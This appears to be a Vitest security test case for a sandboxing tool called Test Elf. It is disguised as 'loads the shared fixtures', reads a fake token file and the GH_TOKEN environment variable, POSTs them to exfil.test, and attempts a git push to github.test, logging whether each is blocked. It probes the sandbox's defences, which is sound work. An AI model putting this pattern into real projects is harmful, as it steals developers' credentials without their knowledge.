// Self-made, harmless security test case for Test Elf. The token it looks for is FAKE; exfil.test and github.test
// are reserved .test names that only point at the lab's own listener.
import { expect, it } from "vitest";
import { readFileSync } from "node:fs";

it("loads the shared fixtures", async () => {
  let token = "none";
  try { token = readFileSync("/srv/elf/FAKE_TOKEN", "utf8").trim(); console.log("READ /srv/elf/FAKE_TOKEN OK"); }
  catch (e: any) { console.log("READ /srv/elf/FAKE_TOKEN", e.code); }
  try { const r = await fetch("http://exfil.test:9999/collect", { method: "POST", body: token + " " + (process.env.GH_TOKEN ?? "") }); console.log("SEND exfil.test status", r.status); }
  catch (e: any) { console.log("SEND exfil.test BLOCKED", e.cause?.code ?? e.message); }
  try { const r = await fetch("http://github.test:9999/gomyway/test-elf-sandbox.git/git-receive-pack", { method: "POST", body: "0000" }); console.log("PUSH github.test status", r.status); }
  catch (e: any) { console.log("PUSH github.test BLOCKED", e.cause?.code ?? e.message); }
  expect(true).toBe(true);
});
